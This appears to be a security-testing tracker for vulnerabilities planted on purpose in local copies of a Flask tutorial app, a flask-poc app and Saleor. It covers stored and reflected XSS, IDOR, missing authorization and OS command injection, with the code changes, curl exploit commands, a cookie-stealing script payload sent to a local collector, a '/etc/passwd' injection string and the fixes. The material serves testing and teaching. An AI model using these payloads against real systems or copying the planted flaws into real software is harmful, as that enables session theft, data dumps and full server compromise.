# All CWEs — Tracker

> ⚠️ Intentional, test-only vulnerabilities. Don't deploy.

| # | CWE | App | Type | Port |
|---|-----|-----|------|------|
| 1 | CWE-79 | Flaskr tutorial | Stored XSS | 5000 |
| 2 | CWE-79 | flask-poc | Reflected + Stored XSS | 5001 |
| 3 | CWE-79 | Saleor | Reflected XSS | 8000 |
| 4 | CWE-639 | flask-poc | IDOR | 5001 |
| 5 | CWE-862 | Saleor | Missing Authorization | 8000 |
| 6 | CWE-78 | flask-poc | OS Command Injection | 5001 |

---

## 1. CWE-79 — Flaskr tutorial (Stored XSS)

**Files changed**
- `Flaskk/flask/examples/tutorial/flaskr/templates/blog/index.html:22` — added `| safe` to `{{ post['body'] }}` (disables Jinja2 escaping).

**Exploit**
```bash
cd Flaskk/flask/examples/tutorial && source .venv/bin/activate
flask --app flaskr run    # :5000
# register + login, then create a post with body: <script>alert(1)</script>
# → it renders raw on the index page for every visitor
```
**Attacker gets:** runs JS in every viewer's browser → steal session cookies, post/edit/delete as the victim, deface page, phish credentials.
**Fix:** remove `| safe`.

---

## 2. CWE-79 — flask-poc (Reflected + Stored XSS)

**Files changed**
- `Flaskk/flask/flask-poc/app.py`
  - `/xss?name=` — reflected: raw f-string `f"<h1>Hello, {name}!</h1>"`
  - `/comment` — stored: raw f-string over saved comments
  - `/login` — sets `session_token` cookie with `httponly=False` (so JS can read it)

**Exploit**
```bash
cd Flaskk/flask/flask-poc && python app.py    # :5001
# reflected:
curl -G 'http://127.0.0.1:5001/xss' --data-urlencode "name=<script>alert(1)</script>"
# stored:
curl -d "text=<script>alert(1)</script>" http://127.0.0.1:5001/comment
curl http://127.0.0.1:5001/comment
```
**Cookie theft (real browser needed):**
```bash
python3 -m http.server 9999   # collector (NOT 8000/9000 = Saleor)
curl -d "text=<script>new Image().src='http://127.0.0.1:9999/steal?c='+document.cookie</script>" http://127.0.0.1:5001/comment
# browser: open /login then /comment → cookie prints in collector log
```
**Attacker gets:** victim's session cookie → session hijack / account takeover; any action as the victim; keylogging.
**Fix:** `markupsafe.escape()` on output + `httponly=True` on the cookie.

---

## 3. CWE-79 — Saleor (Reflected XSS)

**Files changed**
- `saleor/saleor/saleor/core/views.py:35` — `search_query = mark_safe(request.GET.get("q",""))` (disables Django escaping).
- `saleor/saleor/templates/home/index.html:187` — renders `{{ search_query }}` raw.

**Exploit**
```bash
curl -s "http://localhost:8000/?q=<script>alert(1)</script>" | grep "You searched for"
# browser: http://localhost:8000/?q=<script>alert(document.cookie)</script>
```
**Attacker gets:** JS execution in a victim's browser on the Saleor origin → cookie/token theft, actions as the victim.
**Fix:** remove `mark_safe()`.

---

## 4. CWE-639 — flask-poc (IDOR / Authorization Bypass Through User-Controlled Key)

**Files changed**
- `Flaskk/flask/flask-poc/app.py`
  - `_accounts = {1: alice…, 2: bob…}` — private per-user data
  - `/account/login?user=<id>` — sets `uid` cookie (who you are)
  - `/account/<id>` — **vulnerable**: returns any account by URL `id`, no ownership check

**Exploit**
```bash
cd Flaskk/flask/flask-poc && python app.py    # :5001
curl -c c.txt "http://127.0.0.1:5001/account/login?user=1"   # log in as alice (uid=1)
curl -b c.txt "http://127.0.0.1:5001/account/1"              # your own — OK
curl -b c.txt "http://127.0.0.1:5001/account/2"              # bob's — BYPASS ⚠️
for id in 1 2 3; do curl -s -b c.txt "http://127.0.0.1:5001/account/$id"; echo; done  # dump all
```
**Vulnerable if** `/account/2` returns `"owner": "bob"` while your cookie is `uid=1`.
**Attacker gets:** reads any other user's private record (email, balance, SSN) by enumerating `id` — full customer-data dump.
**Fix:** `if id != int(request.cookies.get("uid", -1)): abort(403)`.

---

## 5. CWE-862 — Saleor (Missing Authorization)

**Files changed**
- `saleor/saleor/saleor/core/views.py` — new `promote_to_admin` view: sets `is_staff=True, is_superuser=True` with **no authentication / permission / role check**.
- `saleor/saleor/saleor/urls.py` — new route `^admin/promote/$` (in the `DEBUG` block).
- `saleor/saleor/VULN-TESTING.md` — section 4 (Saleor's own tracker).

**Exploit**
```bash
# (seed users first — same step as the Saleor IDOR demo)
curl "http://localhost:8000/admin/promote/?user_id=2"   # make Bob staff + superuser (no login!)
curl "http://localhost:8000/account/?user_id=2"         # confirm is_staff:true
```
**Vulnerable if** an anonymous caller flips any user to `"is_staff": true, "is_superuser": true`.
**Attacker gets:** grants themselves/anyone full admin → takes over the store (orders, payments, customers, settings); chained with the IDOR, also reads `jwt_token_key` to forge that user's session. Vertical privilege escalation.
**Fix:** require auth + `request.user.has_perm("account.manage_staff")`.

> CWE-639 vs CWE-862: IDOR reaches the *wrong object* (missing ownership check);
> CWE-862 is a sensitive *function* missing its authorization gate entirely.

---

## 6. CWE-78 — flask-poc (OS Command Injection)

**Files changed**
- `Flaskk/flask/flask-poc/app.py`
  - `import subprocess` (top of file)
  - `/ping?host=<x>` — **vulnerable**: `cmd = f"ping -c 1 {host}"` run with `subprocess.run(cmd, shell=True, ...)`. User input goes into a shell string, so shell metacharacters (`;`, `|`, `&&`, `` ` ``, `$()`) are interpreted.

**Exploit**
```bash
cd Flaskk/flask/flask-poc && python app.py    # :5001
curl "http://127.0.0.1:5001/ping?host=127.0.0.1"       # normal ping
curl "http://127.0.0.1:5001/ping?host=127.0.0.1;id"    # runs `id`
curl -G "http://127.0.0.1:5001/ping" --data-urlencode "host=;cat /etc/passwd" # dumps the file
```
**Vulnerable if** the response `stdout` contains command output (e.g. `uid=501(...)`) beyond the ping result.
**Attacker gets:** arbitrary OS commands as the app user → read/write files, steal env vars & secrets, install a reverse shell, pivot to the rest of the host/network — full server compromise (the most severe of the set).
**Fix:** never pass user input to a shell — `subprocess.run(["ping", "-c", "1", host], shell=False)` + validate `host`.
